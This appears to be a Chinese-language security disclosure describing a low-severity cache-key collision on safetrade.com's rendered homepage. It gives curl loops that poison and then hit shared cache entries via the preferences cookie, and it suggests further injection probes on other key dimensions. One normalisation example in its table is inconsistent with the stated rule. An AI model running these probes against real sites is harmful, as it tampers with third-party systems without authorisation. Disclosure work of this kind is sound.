# safe.trade / safetrade.com SSR 片段缓存键归一化碰撞（cache key collision）

## 0. 结论

源站 SSR 首页采用**分段渲染缓存（fragment cache）**，缓存键由若干请求维度拼成：

```
<podhash>:<component>:<locale>:<theme>:<auth>:<currency>
例：3a43dfd5:home-markets:en:light:QQ-ZZ
```

`currency` 来自用户可任意设置的 `preferences` cookie，服务端不校验取值，并对它做了一次
**有损归一化**：`ASCII 大写` + `非 [A-Za-z0-9._] 一律替换为 '-'`。

该归一化**不是单射**（non-injective），多个不同的 currency 串映射到同一个缓存键：

| 输入 | 归一化后的键后缀 |
|---|---|
| `QQ:ZZ` | `QQ-ZZ` |
| `QQ,ZZ` | `QQ-ZZ` |
| `QQ$ZZ` | `QQ-ZZ` |
| `QQ/ZZ` | `QQ-ZZ` |
| `U_D` / `U.D` | 保留（`_` `.` 在白名单内） |
| `UéD` | `U-Z` |
| `UſD`（U+017F） | `U-D` |

因此：请求 A 用 `QQ:ZZ` 预热后，请求 B 用 `QQ-ZZ`（或 `QQ,ZZ` / `QQ$ZZ` / `QQ/ZZ`）
会命中**同一条缓存条目**，页面里渲染出 A 的 `QQ:ZZ` 标签，而 B 自己的偏好状态是 `QQ-ZZ`
—— 跨请求 / 跨用户被投喂了他人渲染的片段。

## 1. 前置条件

1. 目标可达。safetrade.com 前置 Cloudflare；本机挂代理 / 记录代理时必须 `curl --noproxy '*'` 直连，
   否则拿到代理页或被改写的回包，会判成假 MISS。
2. `preferences` cookie 可任意设置：服务端对 `currency` 无白名单、无长度/字符校验
   （`ZZQ`、`QQ:ZZ` 等任意串均被接受并进入渲染）。
3. 目标为多 pod 部署：**缓存是源站 per-pod 的**，同一键在每个 pod 上独立存在，
   预热需要连发 10~12 次以覆盖各 pod。

## 2. 复现

```bash
H='https://safetrade.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# ① 预热：写入 A 的片段
for i in $(seq 12); do
  curl -sS --noproxy '*' -D - -o /dev/null "$H/" \
    -A "$UA" -H 'Cookie: preferences={"currency":"QQ:ZZ"}' \
    | grep -i '^x-render-cacheable'
done
```

期望响应头：

```
HTTP/2 200
x-render-cacheable: MISS render-cacheable:3a43dfd5:home-markets:en:light:QQ-ZZ
```

HTML 中：

```html
<span class="text-xs text-text-secondary">QQ:ZZ</span>   <!-- ×8 -->
```

```bash
# ② 另一个请求（不同偏好值）命中同一键
curl -sS --noproxy '*' -D - "$H/" -A "$UA" \
  -H 'Cookie: preferences={"currency":"QQ-ZZ"}'
```

期望：

```
HTTP/2 200
x-render-cacheable: HIT render-cacheable:3a43dfd5:home-markets:en:light:QQ-ZZ
```

- markets/ranking 表仍为 `QQ:ZZ` ×8（来自①写入的片段）
- 同一响应的 `__NUXT_DATA__` 中自身状态是 `"currency":"QQ-ZZ"` ×3
  → **渲染内容与请求自身状态不一致**，即跨请求内容注入成立。
- 换一对值（`A:B` → `A-B`）可独立复现。
- `cf-cache-status` 恒为 `DYNAMIC`：说明缓存不在 CF 边缘，而在源站 per-pod 共享缓存；
  同一 pod 预热后多次 HIT，持续数十秒。

## 3. 判据（三条同时成立）

1. 两次请求的 `x-render-cacheable` 键字符串**完全相同**，且第一次 `MISS`、第二次 `HIT`。
2. `HIT` 那次返回的 HTML 渲染的是第一次请求的值。
3. `cf-cache-status` 保持 `DYNAMIC`（否则你测的是边缘缓存，另一套机制）。

## 4. 失败常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 永远 MISS | 走了代理 → 加 `--noproxy '*'`；或只发了 1 次，pod 未覆盖 → 连发 10~12 次 |
| 内容不变化 | 用的是 `?currency=` query 而非 `preferences` cookie；query 不参与该键 |
| 碰撞失败 | 拿 ISO 纯字母数字币种（USD/EUR）做碰撞 → 归一化后互不相等；必须用**标点差异** |
| 只看到「值被反射」 | 缺少反向验证：必须先 A 预热、再 B 取 HIT；单发无法区分反射与缓存命中 |
| 疑似 XSS 但打不通 | `currency` 在 HTML 中已转义，无脚本注入面 |

## 5. 影响上限（定级依据）

- 碰撞要求受害者的币种串与验证者**仅标点差异**，实际业务中用户不会自选这种串。
- ISO 纯字母数字币种无法被非 ASCII 同形字 / 控制字符碰撞（`UſD` → `U-D`，不回到 `USD`）。
- 输出已转义，无 XSS；泄露的只是本请求自己可控的字符串。
- 结论：**显示层内容混淆 / 错误报价单位**，定 low。

## 6. 可继续挖掘的方向

同一条缓存键里还有 `locale` / `theme` / `auth` / `component` 等维度。若其中任一维度
也是「用户可控 + 有损归一化」，且碰撞后能改变**语义**（而非仅显示），则危害可升级。
排查姿势：对每个维度分别注入 `:`、`,`、`$`、`/`、`_`、`.`、非 ASCII 同形字，
观察响应头 `x-render-cacheable` 的键是否折叠到同一字符串 —— 键折叠即归一化非单射。